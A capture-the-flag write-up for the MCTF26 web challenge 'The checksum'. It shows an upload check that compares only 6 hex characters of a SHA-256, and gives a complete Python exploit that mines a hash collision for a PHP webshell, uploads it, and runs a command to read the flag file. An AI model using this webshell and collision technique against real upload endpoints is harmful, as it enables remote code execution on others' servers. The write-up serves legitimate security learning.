---
title: "The checksum (PHP Module Tester)"
ctf: "MCTF26"
date: 2026-11-20
category: web
difficulty: easy
points: N/A
flag_format: "MCTF26{...}"
---

# The checksum (PHP Module Tester)

## Where the validation was weak

Upload validation only compared the first 6 hex characters of the uploaded file's SHA-256 against
a hardcoded value. I saw that `allowed.php` listed approved modules with 6-character checksums,
and hashing the downloadable `test.php` gave `sha256(file)[:6] == "6b0c11"`. I only confirmed how
the check worked for sure after I had code execution and pulled the server source:

```php
$hash = hash_file("sha256", $tmpPath);
$hash = substr($hash, 0, 6);
$filename = basename($_FILES["file"]["name"]);
if (!isset($modules[$filename]) || $modules[$filename]["hash"] != $hash) {
    $message = "Invalid module.";
} else {
    move_uploaded_file($tmpPath, $path);
    ob_start(); include $path; $output = ob_get_clean();
    $message = htmlspecialchars($output);
}
```

Only 24 bits were being checked, so a collision was easy to mine by appending a varying comment
to a PHP webshell.

## Mining a colliding shell

I brute-forced a nonce until the shell's SHA-256 started with `6b0c11`, uploaded it as `test.php`,
and ran `cat /var/www/html/flag.txt` through it.

```python
import hashlib, re, html, requests

URL = "http://10.240.28.193/"
PREFIX = "6b0c11"
payload = b'<?php system($_GET["cmd"] ?? "id"); ?>\n<!-- nonce: '
suffix = b' -->\n'

i = 0
while True:
    data = payload + str(i).encode() + suffix
    if hashlib.sha256(data).hexdigest().startswith(PREFIX):
        break
    i += 1

r = requests.post(URL, params={"cmd": "cat /var/www/html/flag.txt"},
                  files={"file": ("test.php", data)}, timeout=30)
out = re.search(r'<div class="output-div">(.*?)</div>', r.text, re.S).group(1)
print(html.unescape(re.sub(r'<[^>]+>', '', out)).strip())
```

Output:

```
MCTF26{cH3ck5uMM3d_4Nd_phpwned}
```

## Flag

```
MCTF26{cH3ck5uMM3d_4Nd_phpwned}
```

## What I took from it

- Six hex characters of a SHA-256 is only 24 bits — that's brute-forceable in a loop.
- The uploaded filename (`test.php`) had to match an approved module, so the collision had to be mined for that exact name.
- Pulling the server source after code execution confirmed the behaviour I'd inferred from the outside.
